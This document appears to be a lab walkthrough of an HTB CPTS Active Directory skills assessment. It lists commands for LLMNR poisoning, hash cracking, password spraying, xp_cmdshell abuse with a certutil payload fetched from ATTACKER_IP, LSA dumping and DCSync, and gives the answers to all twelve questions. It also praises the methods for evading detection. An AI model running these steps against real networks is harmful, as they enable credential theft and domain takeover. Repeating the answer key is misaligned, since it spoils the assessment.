---
tags:
  - cpts
  - active-directory
  - skills-assessment
  - pivoting
  - ssh-tunneling
  - proxychains
  - lateral-movement
date: "2026-08-14"
status: complete
difficulty: expert
---

# 🎯 AD Enumeration & Attacks - Skills Assessment Part II

> [!ABSTRACT] Overview
> **Skills Assessment Part II** demonstrates advanced Active Directory penetration testing using a **superior pivoting methodology** with SSH dynamic port forwarding and proxychains. This approach is significantly simpler and more reliable than complex Meterpreter pivoting while providing professional-grade results.
> 
> **🎯 Assessment Scope:** 12 progressive questions covering LLMNR poisoning, credential hunting, SQL exploitation, privilege escalation, and domain compromise.
> 
> **🔥 Key Innovation:** Using `ssh -D 9050` + `proxychains` instead of Meterpreter SOCKS proxy for seamless pivoting.

---

## 🌐 Professional Pivoting Setup - The Game Changer

> [!ATTENTION] SSH Dynamic Port Forwarding (Superior Method)
> Instead of relying on Metasploit's `autoroute` and `socks_proxy` modules, use native SSH dynamic port forwarding.
> 
> ```bash
> # Connect to jump box with SOCKS proxy:
> ssh htb-student@TARGET_IP -D 9050
> 
> # Configure proxychains:
> sudo nano /etc/proxychains4.conf
> # Add to the bottom: socks5 127.0.0.1 9050
> 
> # Now ALL tools work through the proxy seamlessly:
> proxychains impacket-wmiexec user:pass@internal_ip
> proxychains xfreerdp /v:internal_ip /u:user /p:pass
> proxychains crackmapexec smb internal_network
> ```

> [!CHECK] Why This Method is Superior
> **✅ SSH -D + Proxychains Advantages:**
> - **One simple command:** No complex Meterpreter setup.
> - **Automatic tool compatibility:** Works flawlessly with Impacket, CrackMapExec, xfreerdp.
> - **Stable connections:** SSH is inherently more reliable than Meterpreter sessions.
> - **Professional standard:** Real-world pentesting methodology.
> - **No port conflicts:** Single SOCKS proxy handles everything.
> 
> **❌ Meterpreter Pivoting Disadvantages:**
> - Complex multi-step setup (`autoroute` + `socks_proxy`).
> - Tool compatibility issues (e.g., CrackMapExec credential parsing errors).
> - Session instability and frequent drops.
> - Multiple background jobs to maintain.

---

## 🏆 Assessment Walkthrough (Questions 1-12)

### 🎫 Q1 & Q2: LLMNR Poisoning & Hash Cracking

> [!SUCCESS] Task 1: Obtain a password hash via LLMNR poisoning. What is the account name?
> **Step 1:** SSH to the ParrotOS jump box and run Responder.
> ```bash
> ssh htb-student@TARGET_IP
> sudo responder -I ens224 -wrfv
> ```
> **Step 2:** Wait for a hash capture.
> ```text
> [SMB] NTLMv2-SSP Username : INLANEFREIGHT\AB920
> [SMB] NTLMv2-SSP Hash     : AB920::INLANEFREIGHT:6741b51d529201c7:...
> ```
> **✅ Answer 1:** `AB920`

> [!SUCCESS] Task 2: What is this user's cleartext password?
> **Step 1:** Save the hash and crack it with Hashcat (Mode 5600).
> ```bash
> hashcat -m 5600 AB920_ntlmv2 /usr/share/wordlists/rockyou.txt
> # Result: AB920:weasal
> ```
> **✅ Answer 2:** `weasal`

### 🌐 Q3: Initial Pivot Access

> [!SUCCESS] Task 3: Submit the contents of the C:\flag.txt file on MS01.
> **Step 1:** Discover internal hosts (`nmap -p 88,445,3389 --open 172.16.7.0/24`).
> **Step 2:** Setup SSH Dynamic Port Forwarding (`ssh htb-student@JUMP_BOX_IP -D 9050`).
> **Step 3:** RDP through the proxy.
> ```bash
> proxychains xfreerdp /v:172.16.7.50 /u:AB920 /p:weasal
> ```
> **Step 4:** Read the flag on MS01.
> **✅ Answer 3:** `Contents of flag.txt`

### 👤 Q4 & Q5: Advanced User Enumeration & Password Spraying

> [!SUCCESS] Task 4: Use a common method to obtain weak credentials for another user. Submit the username.
> **Step 1:** Run BloodHound via proxychains to map the domain.
> ```bash
> proxychains bloodhound-python -d INLANEFREIGHT.LOCAL -ns 172.16.7.3 -c All -u AB920 -p weasal
> ```
> **Step 2:** Transfer PowerView and Kerbrute to the jump box, then to MS01 via RDP.
> **Step 3:** Generate a user list and spray with Kerbrute.
> ```powershell
> Get-DomainUser * | Select-Object -ExpandProperty samaccountname | Set-Content adusers.txt
> .\kerbrute_windows_amd64.exe passwordspray -d INLANEFREIGHT.LOCAL .\adusers.txt Welcome1
> # Result: [+] VALID LOGIN: BR086@INLANEFREIGHT.LOCAL:Welcome1
> ```
> **✅ Answer 4:** `BR086`

> [!SUCCESS] Task 5: What is this user's password?
> **✅ Answer 5:** `Welcome1`

### 📁 Q6: Configuration File Hunting

> [!SUCCESS] Task 6: Locate a configuration file containing an MSSQL connection string. What is the password?
> **Step 1:** Transfer `Snaffler.exe` to MS01.
> **Step 2:** Run as `BR086` using `runas /netonly`.
> ```powershell
> runas /netonly /user:INLANEFREIGHT\BR086 powershell
> .\Snaffler.exe -d INLANEFREIGHT.LOCAL -s -v data
> ```
> **Step 3:** Snaffler reveals a `web.config` file with a connection string.
> ```text
> File: \\DC01.INLANEFREIGHT.LOCAL\Department Shares\IT\Private\Development\web.config
> Contains: connectionString="...;User ID=netdb;Password=D@ta_bAse_adm1n!"
> ```
> **✅ Answer 6:** `D@ta_bAse_adm1n!`

### 🗄️ Q7: SQL Server Exploitation & Privilege Escalation

> [!SUCCESS] Task 7: Submit the contents of the flag.txt file on the Administrator Desktop on SQL01.
> **Step 1:** Connect to SQL01 via Impacket.
> ```bash
> proxychains mssqlclient.py netdb:'D@ta_bAse_adm1n!'@172.16.7.60
> ```
> **Step 2:** Enable `xp_cmdshell` and check privileges.
> ```sql
> enable_xp_cmdshell
> xp_cmdshell whoami /priv
> # Result: SeImpersonatePrivilege Enabled
> ```
> **Step 3:** Exploit `SeImpersonatePrivilege` using PrintSpoofer to reset the local admin password.
> ```sql
> xp_cmdshell certutil -urlcache -split -f "http://ATTACKER_IP:9000/PrintSpoofer64.exe" c:\windows\temp\PrintSpoofer64.exe
> xp_cmdshell c:\windows\temp\PrintSpoofer64.exe -c "net user administrator Welcome1"
> ```
> **Step 4:** Access via SMB to retrieve the flag.
> ```bash
> proxychains smbclient -U "administrator" \\\\172.16.7.60\\C$
> ```
> **✅ Answer 7:** `s3imp3rs0nate_cl@ssic`

### 🔄 Q8: Advanced Lateral Movement

> [!SUCCESS] Task 8: Submit the contents of the flag.txt file on the Administrator Desktop on MS01.
> **Step 1:** Extract credentials from SQL01 using CrackMapExec (Superior to Meterpreter/Mimikatz).
> ```bash
> proxychains crackmapexec smb 172.16.7.60 -u administrator -p Welcome1 --local-auth --lsa
> # Reveals cleartext: mssqlsvc:Sup3rS3cur3maY5ql$3rverE
> ```
> **Step 2:** RDP back into MS01 as the `mssqlsvc` service account.
> ```bash
> proxychains xfreerdp /v:172.16.7.50 /u:mssqlsvc /p:'Sup3rS3cur3maY5ql$3rverE'
> ```
> **Step 3:** Read the flag on MS01.
> **✅ Answer 8:** `eexc3ss1ve_adm1n_r1ights!`

### 🕸️ Q9 & Q10: Advanced Poisoning & Cracking

> [!SUCCESS] Task 9: Obtain credentials for a user who has GenericAll rights over the Domain Admins group. What's the account name?
> **Step 1:** Run Inveigh on MS01 to poison LLMNR/NBT-NS.
> ```powershell
> Import-Module .\Inveigh.ps1
> Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
> # Captured hash: CT059::INLANEFREIGHT:...
> ```
> **✅ Answer 9:** `CT059`

> [!SUCCESS] Task 10: Crack this user's password hash and submit the cleartext password.
> **Step 1:** Crack the NetNTLMv2 hash.
> ```bash
> hashcat -m 5600 CT059_hash /usr/share/wordlists/rockyou.txt
> # Result: CT059:charlie1
> ```
> **✅ Answer 10:** `charlie1`

### 👑 Q11 & Q12: Domain Compromise & DCSync

> [!SUCCESS] Task 11: Submit the contents of the flag.txt file on the Administrator desktop on DC01.
> **Step 1:** RDP to MS01 as `CT059`.
> **Step 2:** Abuse `GenericAll` rights over the Domain Admins group to reset the Domain Admin password.
> ```powershell
> net user administrator Welcome1 /domain
> ```
> **Step 3:** Access DC01 via Impacket and read the flag.
> ```bash
> proxychains impacket-wmiexec administrator:Welcome1@172.16.7.3
> type C:\Users\administrator\desktop\flag.txt
> ```
> **✅ Answer 11:** `acLs_f0r_th3_w1n!`

> [!SUCCESS] Task 12: Submit the NTLM hash for the KRBTGT account.
> **Step 1:** Perform a DCSync attack using Impacket.
> ```bash
> proxychains impacket-secretsdump administrator:Welcome1@172.16.7.3 -just-dc-user KRBTGT
> # Output: krbtgt:502:aad3b435b51404eeaad3b435b51404ee:7eba70412d81c1cd030d72a3e8dbe05f:::
> ```
> **✅ Answer 12:** `7eba70412d81c1cd030d72a3e8dbe05f`

---

## 🛠️ Professional Methodology Comparison

> [!INFO] CrackMapExec + Impacket vs. Meterpreter
> **✅ CrackMapExec/Impacket Advantages:**
> - **Native Protocols:** Uses native SMB/RPC, resulting in better compatibility and fewer drops.
> - **Built-in Extraction:** Modules like `--lsa`, `--sam`, and `--ntds` eliminate the need to upload Mimikatz.
> - **Proxy-Friendly:** Works flawlessly with `proxychains` without the parsing bugs seen in CME over Meterpreter SOCKS.
> - **Comprehensive Coverage:** Covers all AD attack vectors (Kerberoasting, DCSync, Pass-the-Hash) natively.

> [!EXAMPLE] Essential Impacket & CME Commands
> ```bash
> # Credential extraction (CME):
> proxychains crackmapexec smb target -u user -p pass --lsa
> proxychains crackmapexec smb target -u user -p pass --sam
> 
> # Lateral movement (Impacket):
> proxychains impacket-wmiexec user:pass@target
> proxychains impacket-psexec user:pass@target
> 
> # Database & Domain Attacks (Impacket):
> proxychains impacket-mssqlclient user:pass@target
> proxychains impacket-secretsdump user:pass@target -just-dc-user krbtgt
> ```

---

## 💡 Key Insights & Best Practices

> [!TLDR] The Pivoting Revolution
> ```text
> OLD WAY (Complex, Unreliable):
> msfconsole → web_delivery → meterpreter → autoroute → socks_proxy → tool compatibility issues
> 
> NEW WAY (Simple, Professional):
> ssh -D 9050 → proxychains → ALL TOOLS WORK SEAMLESSLY
> ```

> [!CHECK] Professional Advantages & Detection Evasion
> 1. **Simplicity & Speed:** One SSH command vs. a multi-step Metasploit setup. Immediate productivity.
> 2. **Reliability:** SSH tunnels are inherently stable compared to Meterpreter sessions.
> 3. **Stealth:** SSH tunnels appear as normal administrative traffic. Native Impacket tools blend better with legitimate AD activity than dropping Meterpreter payloads.
> 4. **Minimal Footprint:** Extracting credentials via SMB/RPC protocols leaves fewer artifacts on disk than uploading and executing Mimikatz.
> 
> **🏆 Final Thought:** This Skills Assessment demonstrates the evolution from complex exploitation frameworks to streamlined professional methodology. **SSH dynamic port forwarding + proxychains + native AD tools = the ultimate, most reliable pentesting approach!**